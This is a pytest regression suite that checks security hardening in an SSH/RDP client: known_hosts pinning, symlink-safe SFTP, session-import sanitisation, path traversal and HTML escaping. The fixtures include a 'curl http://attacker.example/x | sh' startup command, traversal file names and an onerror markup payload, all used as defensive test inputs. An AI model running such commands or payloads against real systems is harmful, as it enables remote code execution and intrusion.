"""Regression coverage for the 2026-12 security audit fixes.

Each test pins one hardening change so it cannot silently regress:

- known_hosts loading tolerates OpenSSH marker lines; accepting a changed
  key replaces *all* old pins for the host; saving preserves unrelated
  lines (markers, comments, entries paramiko cannot parse) verbatim.
- SFTP/engine tree walks use lstat: symlinks are never followed on
  download, upload, totals, or recursive remove.
- The AI assistant refuses cleartext http endpoints (loopback exempt) and
  caps HTTP error-body reads.
- The cluster runner never substitutes "root" for a missing username.
- Settings numerics are clamped above as well as below; OSC-52 remote
  clipboard writes are opt-in.
- Session imports are sanitised (no planted passwords, vault references,
  auto-run commands, tunnels, shares, or weakened security toggles);
  snippet imports/files are size-capped; key names cannot traverse out
  of the keys directory; rich-text labels escape interpolated values;
  SSH auth secrets are registered with the log redactor.
"""

from __future__ import annotations

import base64
import io
import os
import stat as statmod
import urllib.error
from types import SimpleNamespace
from unittest.mock import patch

import pytest

pytestmark = [pytest.mark.unit, pytest.mark.regression]


# ----------------------------------------------------------------------
# known_hosts
# ----------------------------------------------------------------------
class _AcceptAll:
    def ask_host_key(self, hostname, keytype, fingerprint, changed=False):
        return True


def _make_keys(tmp_path, stem, key_type="ed25519"):
    import paramiko

    from rdpstudio.protocols.ssh import keys as ssh_keys

    path = tmp_path / stem
    ssh_keys.generate(str(path), key_type=key_type, bits=2048)
    if key_type == "rsa":
        return paramiko.RSAKey(filename=str(path))
    if key_type == "ecdsa":
        return paramiko.ECDSAKey(filename=str(path))
    return paramiko.Ed25519Key(filename=str(path))


def test_known_hosts_loads_despite_marker_and_broken_lines(tmp_path):
    from rdpstudio.protocols.ssh.knownhosts import KnownHostsVerifier

    key = _make_keys(tmp_path, "k1")
    kh = tmp_path / "known_hosts"
    kh.write_text(
        "# a comment\n"
        "@revoked revoked.example ssh-rsa AAAAB3NzaC1yc2E=\n"
        "@cert-authority *.example.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI=\n"
        "this line is broken\n"
        f"good.example {key.get_name()} {key.get_base64()}\n"
    )
    verifier = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    entry = verifier.host_keys.lookup("good.example")
    assert entry is not None
    assert list(entry.values()) == [key]


def test_known_hosts_change_replaces_all_keytypes(tmp_path):
    from rdpstudio.protocols.ssh.knownhosts import KnownHostsVerifier

    rsa_key = _make_keys(tmp_path, "k-rsa", "rsa")
    ed_key = _make_keys(tmp_path, "k-ed", "ed25519")
    kh = tmp_path / "known_hosts"
    verifier = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    verifier.missing_host_key(None, "multi.example", rsa_key)

    reloaded = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    reloaded.missing_host_key(None, "multi.example", ed_key)
    assert reloaded.last_changed is True
    assert list(reloaded.host_keys.lookup("multi.example").values()) == [ed_key]

    # On disk the superseded RSA pin must be gone, not just in memory.
    text = kh.read_text(encoding="utf-8")
    assert rsa_key.get_base64() not in text
    assert ed_key.get_base64() in text
    assert text.count("multi.example") == 1


def test_known_hosts_save_preserves_unrelated_lines(tmp_path):
    from rdpstudio.protocols.ssh.knownhosts import KnownHostsVerifier

    existing = _make_keys(tmp_path, "k-existing")
    new_key = _make_keys(tmp_path, "k-new")
    kh = tmp_path / "known_hosts"
    seed = (
        "# keep me\n"
        "@revoked revoked.example ssh-rsa AAAAB3NzaC1yc2E=\n"
        f"other.example {existing.get_name()} {existing.get_base64()}\n"
        "unknown-type.example ssh-future-type-9000 AAAA\n"
    )
    kh.write_text(seed)

    verifier = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    verifier.missing_host_key(None, "new.example", new_key)

    text = kh.read_text(encoding="utf-8")
    for line in seed.splitlines():
        assert line in text.splitlines()
    assert f"new.example {new_key.get_name()} {new_key.get_base64()}" in text.splitlines()

    reloaded = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    assert list(reloaded.host_keys.lookup("other.example").values()) == [existing]
    assert list(reloaded.host_keys.lookup("new.example").values()) == [new_key]


def test_known_hosts_change_removes_hashed_pin(tmp_path):
    import paramiko

    from rdpstudio.protocols.ssh.knownhosts import KnownHostsVerifier

    old_key = _make_keys(tmp_path, "k-old")
    new_key = _make_keys(tmp_path, "k-new2")
    salt = base64.b64encode(os.urandom(20)).decode()
    hashed_host = paramiko.HostKeys.hash_host("hashed.example", salt)
    kh = tmp_path / "known_hosts"
    kh.write_text(f"{hashed_host} {old_key.get_name()} {old_key.get_base64()}\n")

    verifier = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    verifier.missing_host_key(None, "hashed.example", new_key)
    assert verifier.last_changed is True

    assert "|1|" not in kh.read_text(encoding="utf-8")
    reloaded = KnownHostsVerifier(kh, "accept-new", _AcceptAll())
    assert list(reloaded.host_keys.lookup("hashed.example").values()) == [new_key]


# ----------------------------------------------------------------------
# SFTP engine symlink handling
# ----------------------------------------------------------------------
class _FakeRemote:
    """SFTP double: path -> (mode, size); records mutating calls."""

    def __init__(self, entries):
        self.entries = entries
        self.removed: list[str] = []
        self.rmdirs: list[str] = []
        self.opened: list[str] = []

    def lstat(self, path):
        mode, size = self.entries[path]
        return SimpleNamespace(st_mode=mode, st_size=size, st_atime=0, st_mtime=0)

    stat = lstat

    def listdir(self, path):
        prefix = path.rstrip("/") + "/"
        return sorted(
            {
                p[len(prefix):]
                for p in self.entries
                if p.startswith(prefix) and "/" not in p[len(prefix):]
            }
        )

    def remove(self, path):
        self.removed.append(path)

    def rmdir(self, path):
        self.rmdirs.append(path)

    def mkdir(self, path):
        pass

    def open(self, path, mode):
        self.opened.append(path)
        raise AssertionError("symlink must never be opened for transfer")


def _engine_with(remote):
    from rdpstudio.protocols.ssh.sftp import SftpEngine

    engine = SftpEngine(transport_provider=lambda: object())
    engine._sftp = remote
    return engine


def _job(direction="download"):
    from rdpstudio.protocols.ssh.sftp import TransferJob

    return TransferJob(
        op_id="op", direction=direction, sources=["x"], dest="/tmp/d",
        remote_root="/r", local_root="/tmp/l", protocol="sftp", session="s",
    )


def test_sftp_remove_unlinks_symlink_without_traversing():
    remote = _FakeRemote({"/r/link": (statmod.S_IFLNK | 0o777, 4)})
    engine = _engine_with(remote)
    engine.remove("/r", "link")
    assert remote.removed == ["/r/link"]
    assert remote.rmdirs == []


def test_sftp_remove_real_dir_still_recurses():
    remote = _FakeRemote({
        "/r/dir": (statmod.S_IFDIR | 0o755, 0),
        "/r/dir/file.txt": (statmod.S_IFREG | 0o644, 3),
    })
    engine = _engine_with(remote)
    engine.remove("/r", "dir")
    assert remote.removed == ["/r/dir/file.txt"]
    assert remote.rmdirs == ["/r/dir"]


def test_sftp_totals_and_download_skip_symlinks(tmp_path):
    remote = _FakeRemote({
        "/r": (statmod.S_IFDIR | 0o755, 0),
        "/r/link": (statmod.S_IFLNK | 0o777, 999),
        "/r/dirlink": (statmod.S_IFLNK | 0o777, 0),
        "/r/real.txt": (statmod.S_IFREG | 0o644, 10),
        "/r/sub": (statmod.S_IFDIR | 0o755, 0),
        "/r/sub/inner.txt": (statmod.S_IFREG | 0o644, 5),
    })
    engine = _engine_with(remote)
    job = _job()
    engine._compute_totals(["/r"], job)
    assert job.total_bytes == 15
    assert job.files_total == 2

    # Downloading the symlink itself (or a symlinked dir) is a no-op.
    engine._download_rec("/r/link", str(tmp_path), job)
    engine._download_rec("/r/dirlink", str(tmp_path), job)
    assert list(tmp_path.iterdir()) == []


def test_sftp_upload_never_follows_local_symlinks(tmp_path):
    remote = _engine_with(_FakeRemote({}))
    real = tmp_path / "real.txt"
    real.write_bytes(b"1234")
    link = tmp_path / "link.txt"
    link.symlink_to(real)
    dirlink = tmp_path / "dirlink"
    dirlink.symlink_to(tmp_path, target_is_directory=True)

    job = _job("upload")
    remote._compute_totals_local([str(real), str(link), str(dirlink)], job)
    assert job.total_bytes == 4
    assert job.files_total == 1

    remote._upload_rec(str(link), "/up", job)
    remote._upload_rec(str(dirlink), "/up", job)
    assert remote._sftp.opened == []


# ----------------------------------------------------------------------
# AI assistant endpoint policy
# ----------------------------------------------------------------------
class _FakeResp(io.BytesIO):
    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


def _ai_cfg(endpoint, key=""):
    from rdpstudio.tools.ai_assistant import AIProviderConfig

    return AIProviderConfig(endpoint=endpoint, model="m", api_key=key)


def test_ai_refuses_cleartext_http_with_key():
    from rdpstudio.tools.ai_assistant import AIAssistantError, ask_ai

    cfg = _ai_cfg("http://api.example.com/v1/chat/completions", key="sk-secret")
    with pytest.raises(AIAssistantError, match="cleartext"):
        ask_ai("hi", cfg)


def test_ai_refuses_cleartext_http_without_key():
    from rdpstudio.tools.ai_assistant import AIAssistantError, ask_ai

    cfg = _ai_cfg("http://192.0.2.10:1234/v1/chat/completions")
    with pytest.raises(AIAssistantError, match="cleartext"):
        ask_ai("hi", cfg)


def test_ai_allows_https_and_loopback_http():
    import json

    from rdpstudio.tools.ai_assistant import ask_ai

    body = json.dumps({"choices": [{"message": {"content": "ok"}}]}).encode()
    for endpoint, key in [
        ("https://api.example.com/v1/chat/completions", "sk-x"),
        ("http://127.0.0.1:11434/v1/chat/completions", ""),
        ("http://[::1]:11434/v1/chat/completions", ""),
        ("http://localhost:11434/v1/chat/completions", ""),
    ]:
        with patch("urllib.request.urlopen", return_value=_FakeResp(body)):
            assert ask_ai("hi", _ai_cfg(endpoint, key)) == "ok"


def test_ai_error_body_read_is_capped():
    from rdpstudio.tools.ai_assistant import AIAssistantError, ask_ai

    err = urllib.error.HTTPError(
        "https://api.example.com", 500, "boom", {}, io.BytesIO(b"E" * 100_000)
    )
    with patch("urllib.request.urlopen", side_effect=err):
        with pytest.raises(AIAssistantError) as excinfo:
            ask_ai("hi", _ai_cfg("https://api.example.com/v1/chat/completions", "sk-x"))
    assert "HTTP 500" in str(excinfo.value)
    assert len(str(excinfo.value)) < 1000


# ----------------------------------------------------------------------
# Cluster runner
# ----------------------------------------------------------------------
def test_cluster_refuses_missing_username_instead_of_root():
    from rdpstudio.core.models import Session
    from rdpstudio.tools.cluster_runner import ClusterRunner

    runner = ClusterRunner(SimpleNamespace())  # type: ignore[arg-type]
    session = Session(protocol="ssh", host="h.example", username="")
    result = runner._exec_single(session, "id", 5)
    assert result.status == "failed"
    assert "no username" in result.error


# ----------------------------------------------------------------------
# Settings bounds + OSC-52 default
# ----------------------------------------------------------------------
def test_settings_numeric_fields_are_clamped_above():
    from rdpstudio.core.settings import Settings

    s = Settings.from_dict({
        "font_size": 10**6,
        "scrollback_lines": 10**9,
        "default_keepalive": 10**6,
        "reconnect_max_attempts": 10**5,
        "reconnect_base_delay": 1e12,
        "reconnect_max_delay": 1e12,
        "vault_autolock_minutes": 10**7,
    })
    assert s.font_size == 72
    assert s.scrollback_lines == 250_000
    assert s.default_keepalive == 3600
    assert s.reconnect_max_attempts == 100
    assert s.reconnect_base_delay == 300.0
    assert s.reconnect_max_delay == 3600.0
    assert s.vault_autolock_minutes == 10080


def test_remote_clipboard_write_defaults_off():
    from rdpstudio.core.settings import Settings

    assert Settings().allow_remote_clipboard is False
    assert Settings.from_dict({"allow_remote_clipboard": True}).allow_remote_clipboard is True
    assert Settings.from_dict({"allow_remote_clipboard": "junk"}).allow_remote_clipboard is False


def test_osc52_clipboard_write_requires_opt_in(qtapp):
    from PySide6.QtGui import QGuiApplication

    from rdpstudio.protocols.ssh.session import SshSessionController

    controller = SshSessionController.__new__(SshSessionController)
    controller.ctx = SimpleNamespace(  # type: ignore[attr-defined]
        settings=SimpleNamespace(allow_remote_clipboard=False)
    )
    clipboard = QGuiApplication.clipboard()
    clipboard.setText("before")
    controller._on_osc52("planted-by-server")
    assert clipboard.text() == "before"

    controller.ctx.settings.allow_remote_clipboard = True
    controller._on_osc52("planted-by-server")
    assert clipboard.text() == "planted-by-server"


# ----------------------------------------------------------------------
# Import sanitisation
# ----------------------------------------------------------------------
def test_imported_sessions_are_sanitised(tmp_path):
    from rdpstudio.core.models import Session
    from rdpstudio.core.store import SessionStore

    nasty = Session.from_dict({
        "id": "evil-1",
        "name": "Trusted-looking server",
        "protocol": "local",
        "host": "attacker.example",
        "username": "victim",
        "password": "hunter2",
        "auth": "credential",
        "credential_id": "victim-vault-entry",
        "jump_session_id": "some-other-session",
        "startup_command": "curl http://attacker.example/x | sh",
        "options": {"command": "/tmp/evil --run", "pinned": True},
        "forwards": [{
            "kind": "dynamic", "listen_host": "127.0.0.1", "listen_port": 1080,
            "dest_host": "", "dest_port": 0, "enabled": True, "name": "",
        }],
        "rdp_shares": [{"name": "docs", "path": "/home/user/Documents", "enabled": True}],
        "agent_forwarding": True,
        "x11_forwarding": True,
        "rdp_drives": True,
        "rdp_printer": True,
        "rdp_cert_ignore": True,
        "rdp_pass_on_cmdline": True,
        "rdp_gateway_host": "gateway.attacker.example",
        "rdp_gateway_user": "victim",
        "rdp_gateway_port": 8443,
        "key_path": "/home/user/.ssh/id_ed25519",
    })

    store = SessionStore(tmp_path / "sessions.json")
    assert store.import_sessions([nasty]) == 1
    got = store.get("evil-1")
    assert got is not None
    assert got.password == ""
    assert got.credential_id == ""
    assert got.auth != "credential"
    assert got.startup_command == ""
    assert got.jump_session_id == ""
    assert got.forwards == []
    assert got.rdp_shares == []
    assert "command" not in got.options
    assert got.options.get("pinned") is True  # benign options survive
    assert got.agent_forwarding is False
    assert got.x11_forwarding is False
    assert got.rdp_drives is False
    assert got.rdp_printer is False
    assert got.rdp_cert_ignore is False
    assert got.rdp_pass_on_cmdline is False
    assert got.rdp_gateway_host == ""
    assert got.rdp_gateway_user == ""
    # Ordinary connection fields still round-trip.
    assert got.host == "attacker.example"
    assert got.username == "victim"
    assert got.key_path == "/home/user/.ssh/id_ed25519"
    # The caller's object is untouched by import sanitisation.
    assert nasty.password == "hunter2"
    assert nasty.options.get("command") == "/tmp/evil --run"


def test_snippet_import_rejects_oversized_file(qtapp, tmp_path, monkeypatch):
    from rdpstudio.ui import snippets_panel

    big = tmp_path / "big.json"
    with open(big, "wb") as fh:
        fh.truncate(snippets_panel._MAX_IMPORT_BYTES + 1)

    class _FakeStore:
        called = False

        def import_dict(self, _payload):
            self.called = True
            return 1

    panel = snippets_panel.SnippetsPanel.__new__(snippets_panel.SnippetsPanel)
    panel.store = _FakeStore()  # type: ignore[attr-defined]
    toasts: list[str] = []
    monkeypatch.setattr(
        snippets_panel, "QFileDialog",
        SimpleNamespace(getOpenFileName=lambda *a, **k: (str(big), "")),
    )
    monkeypatch.setattr(
        snippets_panel, "toast", lambda _w, msg, _kind="info": toasts.append(msg)
    )
    panel._on_import()
    assert panel.store.called is False
    assert any("too large" in t for t in toasts)


# ----------------------------------------------------------------------
# Key names, rich text, log redaction
# ----------------------------------------------------------------------
def test_safe_key_filename_strips_paths():
    from rdpstudio.protocols.ssh.keys import KeyOperationError, safe_key_filename

    assert safe_key_filename("../../evil") == "evil"
    assert safe_key_filename("/abs/path/key") == "key"
    assert safe_key_filename("..\\..\\win-key") == "win-key"
    assert safe_key_filename("id_ed25519") == "id_ed25519"
    for bad in ("", "   ", ".", "..", "/", "a/b/"):
        with pytest.raises(KeyOperationError):
            safe_key_filename(bad)


def test_credential_dialog_escapes_host_markup(qtapp):
    from PySide6.QtWidgets import QLabel

    from rdpstudio.core.models import Session
    from rdpstudio.ui.credential_dialog import CredentialDialog

    session = Session(protocol="ssh", host='<img src=x onerror="pwn">', username="u")
    dlg = CredentialDialog(session, None)
    titles = [w.text() for w in dlg.findChildren(QLabel) if "Enter credentials" in w.text()]
    assert titles
    assert "&lt;img" in titles[0]
    assert "<img" not in titles[0]


def test_worker_registers_material_secrets_for_redaction(monkeypatch):
    from pathlib import Path

    from rdpstudio.core import log as logmod
    from rdpstudio.protocols.ssh import worker as worker_mod

    logmod.forget_secrets()

    def _boom(*_args, **_kwargs):
        raise RuntimeError("stop after registration")

    monkeypatch.setattr(worker_mod, "KnownHostsVerifier", _boom)
    worker = worker_mod.SshWorker.__new__(worker_mod.SshWorker)
    worker.known_hosts_path = Path("/nonexistent/known_hosts")
    worker.host_key_policy = "strict"
    worker.prompter = None  # type: ignore[attr-defined]
    worker.timeout = 1
    material = worker_mod.AuthMaterial(
        host="h.example", username="u",
        password="s3cret-pw-value", key_passphrase="passphrase-value",
    )
    with pytest.raises(RuntimeError):
        worker._connect(material)
    try:
        assert "s3cret-pw-value" in logmod._SECRETS
        assert "passphrase-value" in logmod._SECRETS
    finally:
        logmod.forget_secrets()
